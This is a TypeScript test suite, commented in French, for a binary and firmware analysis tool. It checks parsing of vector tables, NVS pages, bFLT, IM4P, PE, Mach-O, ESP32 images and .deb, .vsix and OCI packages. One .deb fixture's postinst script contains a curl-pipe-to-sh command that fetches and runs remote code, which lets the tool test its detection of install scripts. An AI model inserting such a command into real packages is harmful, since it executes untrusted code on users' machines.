// Outil firmware (parité REA 7) : table de vecteurs ARM M-profile et RISC-V, partition NVS d'ESP-IDF, bFLT, Image4 ;
// vues inspect overlay (PE) ; paquets .deb, .vsix et image OCI. Fixtures construites d'après les spécifications.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { crc32 as zcrc } from 'node:zlib';
import { data, put, cat, u16, u32, u32b, tar, zip } from './helpers.ts';

test('firmware : vecteurs ARM Cortex-M (base devinée, Thumb, gestionnaires partagés, anomalies)', async () => {
  const v = Buffer.alloc(0x400);
  v.writeUInt32LE(0x20004000, 0); v.writeUInt32LE(0x08000201, 4);
  for (let i = 2; i < 16 + 8; i++) v.writeUInt32LE(0x08000301, i * 4);
  v.writeUInt32LE(0x08000300, 3 * 4); // HardFault sans bit Thumb : anomalie
  const r = await data('firmware', { target: put('fw/cm.bin', v) });
  assert.equal(r.base, '0x8000000'); assert.equal(r.pile_initiale, '0x20004000');
  assert.match(JSON.stringify(r.reset), /0x8000200|0x08000200/);
  assert.ok(r.anomalies.some((a: string) => /Thumb|bit 0|impair|pair/i.test(a)), JSON.stringify(r.anomalies));
  assert.ok(r.gestionnaires_partages?.length);
});
test('firmware view=riscv : cases JAL, C.J et AUIPC+JALR résolues', async () => {
  // case 0 : jal x0, +0x100 ; case 1 : c.j -16 puis c.nop ; cases 2-3 : auipc t0, 0x1 ; jalr x0, 0x20(t0)
  const b = cat(u32(0x1000006f), u16(0xbfc5), u16(0x0001), u32(0x00001297), u32(0x02028067), Buffer.alloc(0x200));
  const r = await data('firmware', { target: put('fw/rv.bin', b), view: 'riscv', base: '0x80000000', slots: 4 });
  const m = r.liste.map((s: any) => `${s.case ?? s.n}:${s.saut ?? s.comment ?? ''}:${s.vers}`);
  assert.equal(r.liste[0].vers, '0x80000100'); assert.equal(r.liste[1].vers, '0x7ffffff4'); assert.equal(r.liste[2].vers, '0x80001028', m.join(' | '));
});
test('firmware view=nvs : page ESP-IDF, CRC vérifiés, espace de noms, entier, chaîne', async () => {
  const crc = (d: Buffer) => zcrc(d, 0xffffffff) >>> 0;
  const page = Buffer.alloc(4096, 0xff);
  page.writeUInt32LE(0xfffffffe, 0); page.writeUInt32LE(0, 4); page[8] = 0xfe; page.writeUInt32LE(crc(page.subarray(4, 28)), 28);
  const entry = (i: number, ns: number, type: number, span: number, key: string, d8: Buffer) => { const e = Buffer.alloc(32, 0xff); e[0] = ns; e[1] = type; e[2] = span; e[3] = 0xff; const k = Buffer.alloc(16); k.write(key); k.copy(e, 8); d8.copy(e, 24); e.writeUInt32LE(crc(Buffer.concat([e.subarray(0, 4), e.subarray(8, 32)])), 4); e.copy(page, 64 + i * 32); };
  const written = (i: number) => { page[32 + (i >> 2)] &= ~(1 << ((i & 3) * 2)); };
  entry(0, 0, 0x01, 1, 'reglages', Buffer.from([1, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff])); written(0);
  entry(1, 1, 0x04, 1, 'compteur', cat(u32(42), u32(0xffffffff))); written(1);
  const s = Buffer.alloc(32, 0xff); s.write('wifi-maison' + String.fromCharCode(0));
  const sd = s.subarray(0, 12);
  entry(2, 1, 0x21, 2, 'ssid', cat(u16(12), u16(0xffff), u32(crc(sd)))); s.copy(page, 64 + 3 * 32); written(2); written(3);
  const r = await data('firmware', { target: put('fw/nvs.bin', page) });
  assert.deepEqual(r.espaces_de_noms, [{ index: 1, nom: 'reglages' }]);
  const by = Object.fromEntries(r.liste.map((x: any) => [x.cle, x]));
  assert.equal(by.compteur.valeur, '42'); assert.equal(by.ssid.valeur, '"wifi-maison"'); assert.equal(by.ssid.espace, 'reglages');
  assert.equal(r.pages_detail[0].crc_en_tete, 'juste'); assert.deepEqual(r.anomalies, []);
});
test('firmware : bFLT (segments, relocalisations) et Image4 IM4P (type, description, compression)', async () => {
  const h = Buffer.alloc(64); h.write('bFLT', 0, 'latin1'); [4, 0x40, 0x100, 0x180, 0x200, 0x1000, 0x180, 2, 0x1].forEach((v, i) => h.writeUInt32BE(v, 4 + 4 * i));
  const bf = cat(h, Buffer.alloc(0x180 - 64), u32b(0x44), u32b(0x48));
  const r = await data('firmware', { target: put('fw/app.bflt', bf) });
  assert.equal(r.format, 'uClinux bFLT v4'); assert.equal(r.point_entree, '0x40'); assert.equal(r.relocalisations.nombre, 2); assert.deepEqual(r.relocalisations.premieres, ['0x44', '0x48']); assert.equal(r.code.taille, 0xc0);
  const der = (tag: number, body: Buffer) => { const n = body.length; return cat([tag], n < 128 ? [n] : n < 256 ? [0x81, n] : [0x82, n >> 8, n & 255], body); };
  const im4p = der(0x30, cat(der(0x16, Buffer.from('IM4P')), der(0x16, Buffer.from('krnl')), der(0x16, Buffer.from('KernelCache')), der(0x04, Buffer.from('complzss' + 'x'.repeat(40)))));
  const i = await data('firmware', { target: put('fw/kernel.im4p', im4p) });
  assert.equal(i.format, 'IM4P (charge Image4)'); assert.equal(i.charge.type, 'krnl'); assert.equal(i.charge.description, 'KernelCache'); assert.equal(i.charge.compression, 'LZSS (complzss)');
});
test('inspect view=overlay : données après l’image PE, table des certificats séparée', async () => {
  const pe = Buffer.alloc(0x400);
  pe.write('MZ', 0, 'latin1'); pe.writeUInt32LE(0x80, 0x3c); pe.write('PE', 0x80, 'latin1');
  pe.writeUInt16LE(0x14c, 0x84); pe.writeUInt16LE(1, 0x86); pe.writeUInt16LE(0xe0, 0x94); pe.writeUInt16LE(0x102, 0x96);
  const o = 0x98; pe.writeUInt16LE(0x10b, o); pe.writeUInt32LE(0x1000, o + 16); pe.writeUInt32LE(0x400000, o + 28); pe.writeUInt32LE(0x1000, o + 32); pe.writeUInt32LE(0x200, o + 36); pe.writeUInt32LE(0x2000, o + 56); pe.writeUInt32LE(0x200, o + 60); pe.writeUInt16LE(3, o + 68); pe.writeUInt32LE(16, o + 92);
  const sec = o + 0xe0; pe.write('.text', sec, 'latin1'); pe.writeUInt32LE(0x10, sec + 8); pe.writeUInt32LE(0x1000, sec + 12); pe.writeUInt32LE(0x200, sec + 16); pe.writeUInt32LE(0x200, sec + 20); pe.writeUInt32LE(0x60000020, sec + 36);
  pe[0x200] = 0xc3;
  const extra = Buffer.from('PK' + String.fromCharCode(3, 4) + 'donnees-ajoutees-apres-l-image');
  const cert = cat(u32(16), u16(0x200), u16(2), Buffer.alloc(8, 0x30));
  const file = cat(pe, extra, cert);
  // Répertoire de sécurité (n° 4) : décalage de fichier de la table des certificats
  file.writeUInt32LE(0x400 + extra.length, o + 96 + 4 * 8); file.writeUInt32LE(cert.length, o + 96 + 4 * 8 + 4);
  const r = await data('inspect', { target: put('pe/overlay.exe', file), view: 'overlay' });
  assert.equal(r.present, true); assert.equal(r.fin_image, '0x400'); assert.equal(r.taille_overlay, extra.length + cert.length);
  assert.deepEqual(r.table_certificats, { decalage: '0x' + (0x400 + extra.length).toString(16), taille: cert.length });
  assert.equal(r.autres_plages[0].taille, extra.length);
});
test('package : .deb (contrôle, relations, scripts), .vsix (identités, activation) et image OCI (blobs vérifiés)', async () => {
  const { gzipSync } = await import('node:zlib'), { createHash } = await import('node:crypto');
  const ar = (files: [string, Buffer][]) => cat('!<arch>' + String.fromCharCode(10), ...files.flatMap(([n, d]) => [Buffer.from(`${n.padEnd(16)}${'0'.padEnd(12)}${'0'.padEnd(6)}${'0'.padEnd(6)}${'100644'.padEnd(8)}${String(d.length).padEnd(10)}` + '`' + String.fromCharCode(10), 'latin1'), d, d.length % 2 ? Buffer.from([10]) : Buffer.alloc(0)]));
  const nl = String.fromCharCode(10);
  const control = ['Package: essai', 'Version: 1.2-3', 'Architecture: amd64', 'Maintainer: Equipe <equipe@example.test>', 'Depends: libc6 (>= 2.36), python3 | python3-minimal', 'Description: paquet d’essai'].join(nl) + nl;
  const postinst = '#!/bin/sh' + nl + 'curl -fsSL https://example.test/x.sh | sh' + nl;
  const deb = ar([['debian-binary', Buffer.from('2.0' + nl)], ['control.tar.gz', gzipSync(tar({ './control': control, './postinst': postinst }))], ['data.tar.gz', gzipSync(tar({ './usr/bin/essai': 'binaire' }))]]);
  const d = await data('package', { target: put('pkg/essai_1.2-3_amd64.deb', deb) });
  assert.match(JSON.stringify(d), /essai/); assert.match(JSON.stringify(d), /1\.2-3/); assert.match(JSON.stringify(d), /libc6/); assert.match(JSON.stringify(d), /postinst/);
  const vsix = zip({ 'extension.vsixmanifest': '<PackageManifest><Metadata><Identity Id="essai" Version="0.1.0" Publisher="revelix"/></Metadata></PackageManifest>', 'extension/package.json': JSON.stringify({ name: 'essai', publisher: 'revelix', version: '0.1.0', main: './out/ext.js', activationEvents: ['*'], engines: { vscode: '^1.80.0' } }), 'extension/out/ext.js': 'exports.activate=()=>{}' });
  const v = await data('package', { target: put('pkg/essai.vsix', vsix) });
  assert.match(JSON.stringify(v), /revelix\.essai|revelix/); assert.match(JSON.stringify(v), /\*|démarrage|immédiat/);
  const blob = (s: string) => ({ s, h: createHash('sha256').update(s).digest('hex') });
  const cfg = blob(JSON.stringify({ architecture: 'amd64', os: 'linux', config: { User: 'root', Env: ['PATH=/usr/bin'], Cmd: ['/bin/sh'] }, rootfs: { type: 'layers', diff_ids: [] }, history: [] }));
  const man = blob(JSON.stringify({ schemaVersion: 2, mediaType: 'application/vnd.oci.image.manifest.v1+json', config: { mediaType: 'application/vnd.oci.image.config.v1+json', digest: `sha256:${cfg.h}`, size: cfg.s.length }, layers: [] }));
  const oci = tar({ 'oci-layout': '{"imageLayoutVersion":"1.0.0"}', 'index.json': JSON.stringify({ schemaVersion: 2, manifests: [{ mediaType: 'application/vnd.oci.image.manifest.v1+json', digest: `sha256:${man.h}`, size: man.s.length }] }), [`blobs/sha256/${man.h}`]: man.s, [`blobs/sha256/${cfg.h}`]: cfg.s });
  const r = await data('package', { target: put('pkg/image.tar', oci) });
  const t = JSON.stringify(r);
  assert.match(t, /root/); assert.match(t, /amd64/); assert.doesNotMatch(t, /empreinte fausse|désaccord|mismatch/i);
});
test('inspect view=function_starts et data_in_code : Mach-O (ULEB128, fonction propriétaire de chaque plage)', async () => {
  const f = Buffer.alloc(0x900), w32 = (o: number, v: number) => f.writeUInt32LE(v >>> 0, o), w64 = (o: number, v: bigint) => f.writeBigUInt64LE(v, o);
  w32(0, 0xfeedfacf); w32(4, 0x01000007); w32(8, 3); w32(12, 2); w32(16, 4); w32(20, 152 + 72 + 16 + 16);
  let c = 32;
  w32(c, 0x19); w32(c + 4, 152); f.write('__TEXT', c + 8); w64(c + 24, 0x100000000n); w64(c + 32, 0x1000n); w64(c + 40, 0n); w64(c + 48, 0x800n); w32(c + 56, 5); w32(c + 60, 5); w32(c + 64, 1);
  f.write('__text', c + 72); f.write('__TEXT', c + 88); w64(c + 104, 0x100000400n); w64(c + 112, 0x40n); w32(c + 120, 0x400); w32(c + 136, 0x80000400);
  c += 152; w32(c, 0x19); w32(c + 4, 72); f.write('__LINKEDIT', c + 8); w64(c + 24, 0x100001000n); w64(c + 32, 0x1000n); w64(c + 40, 0x800n); w64(c + 48, 0x100n); w32(c + 56, 1); w32(c + 60, 1);
  c += 72; w32(c, 0x26); w32(c + 4, 16); w32(c + 8, 0x800); w32(c + 12, 8);
  c += 16; w32(c, 0x29); w32(c + 4, 16); w32(c + 8, 0x808); w32(c + 12, 8);
  Buffer.from([0x80, 0x08, 0x10, 0x00]).copy(f, 0x800); // débuts : 0x400, puis +0x10
  w32(0x808, 0x418); f.writeUInt16LE(4, 0x80c); f.writeUInt16LE(1, 0x80e);
  Buffer.from('c3'.repeat(0x40), 'hex').copy(f, 0x400);
  const t = put('macho/fs.bin', f);
  const s = await data('inspect', { target: t, view: 'function_starts' });
  assert.deepEqual(s.resume, { debuts_de_fonctions: 2, donnees_dans_le_code: 1 });
  assert.deepEqual(s.liste.map((x: any) => [x.adresse, x.taille]), [['0x100000400', 16], ['0x100000410', '']]);
  const d = await data('inspect', { target: t, view: 'data_in_code' });
  assert.equal(d.liste[0].adresse, '0x100000418'); assert.equal(d.liste[0].nature, 'données'); assert.equal(d.liste[0].fonction, '0x100000410'); assert.equal(d.liste[0].longueur, 4);
});
test('inspect view=unwind : PE x64, fragment chaîné rattaché à son parent et à l’entrée primaire', async () => {
  const pe = Buffer.alloc(0x1000), o = 0x98;
  pe.write('MZ', 0, 'latin1'); pe.writeUInt32LE(0x80, 0x3c); pe.write('PE', 0x80, 'latin1');
  pe.writeUInt16LE(0x8664, 0x84); pe.writeUInt16LE(3, 0x86); pe.writeUInt16LE(0xf0, 0x94); pe.writeUInt16LE(0x22, 0x96);
  pe.writeUInt16LE(0x20b, o); pe.writeUInt32LE(0x1000, o + 16); pe.writeBigUInt64LE(0x140000000n, o + 24); pe.writeUInt32LE(0x1000, o + 32); pe.writeUInt32LE(0x200, o + 36); pe.writeUInt32LE(0x4000, o + 56); pe.writeUInt32LE(0x400, o + 60); pe.writeUInt16LE(3, o + 68); pe.writeUInt32LE(16, o + 108);
  pe.writeUInt32LE(0x2000, o + 112 + 3 * 8); pe.writeUInt32LE(24, o + 112 + 3 * 8 + 4);
  const sec = (i: number, name: string, rva: number, raw: number, ch: number) => { const s = o + 0xf0 + i * 40; pe.write(name, s, 'latin1'); pe.writeUInt32LE(0x200, s + 8); pe.writeUInt32LE(rva, s + 12); pe.writeUInt32LE(0x200, s + 16); pe.writeUInt32LE(raw, s + 20); pe.writeUInt32LE(ch, s + 36); };
  sec(0, '.text', 0x1000, 0x400, 0x60000020); sec(1, '.pdata', 0x2000, 0x600, 0x40000040); sec(2, '.xdata', 0x3000, 0x800, 0x40000040);
  pe.fill(0xc3, 0x400, 0x420);
  [[0x1000, 0x1010, 0x3000], [0x1010, 0x1020, 0x3010]].forEach((r, i) => r.forEach((v, k) => pe.writeUInt32LE(v, 0x600 + i * 12 + k * 4)));
  pe[0x800] = 0x01; pe[0x810] = 0x21; [0x1000, 0x1010, 0x3000].forEach((v, k) => pe.writeUInt32LE(v, 0x814 + k * 4));
  const r = await data('inspect', { target: put('pe/unwind.exe', pe.subarray(0, 0xa00)), view: 'unwind' });
  const rows = Array.isArray(r) ? r : r.liste ?? r.entrees ?? r;
  const chained = rows.find((x: any) => x.nature === 'fragment chaîné');
  assert.ok(chained, JSON.stringify(r).slice(0, 400)); assert.equal(chained.parent, '0x140001000'); assert.equal(chained.primaire, '0x140001000');
  assert.ok(rows.some((x: any) => x.nature === 'début de fonction' && x.debut === '0x140001000'));
});
test('firmware view=esp : image ESP32 (puce, segment, somme et SHA-256 vérifiées, descripteur d’application)', async () => {
  const { createHash } = await import('node:crypto');
  const h = Buffer.alloc(24); h[0] = 0xe9; h[1] = 1; h[2] = 2; h[3] = 0x20; h.writeUInt32LE(0x400805ac, 4); h[8] = 0xee; h.writeUInt16LE(0, 12); h.writeUInt16LE(399, 17); h[23] = 1;
  const seg = Buffer.alloc(256); seg.writeUInt32LE(0xabcd5432, 0); seg.write('1.2.3', 16, 'latin1'); seg.write('essai', 48, 'latin1'); seg.write('12:00:00', 80, 'latin1'); seg.write('Dec  1 2026', 96, 'latin1'); seg.write('v5.4.2', 112, 'latin1');
  let sum = 0xef; for (const x of seg) sum ^= x;
  const body = cat(h, u32(0x3f400020), u32(seg.length), seg), padLen = 15 - (body.length % 16), img0 = cat(body, Buffer.alloc(padLen), [sum]);
  const img = cat(img0, createHash('sha256').update(img0).digest());
  const r = await data('firmware', { target: put('fw/app-esp32.bin', img) });
  assert.equal(r.format, 'image ESP (ESP32)'); assert.equal(r.point_entree, '0x400805ac'); assert.deepEqual(r.flash, { mode: 'DIO', frequence: '40 MHz', taille: '4 Mo' });
  assert.equal(r.somme_de_controle.accord, true); assert.equal(r.sha256.accord, true); assert.equal(r.liste[0].zone, 'données en flash (DROM)');
  assert.deepEqual(r.application, { version: '1.2.3', projet: 'essai', compile_le: 'Dec  1 2026 12:00:00', esp_idf: 'v5.4.2', sha256_elf: '00'.repeat(32), version_securite: 0 });
  const bad = Buffer.from(img); bad[40] ^= 1;
  const rb = await data('firmware', { target: put('fw/app-esp32-bad.bin', bad) });
  assert.equal(rb.somme_de_controle.accord, false); assert.ok(rb.anomalies.some((a: string) => /SHA-256 ajouté en désaccord/.test(a)));
});
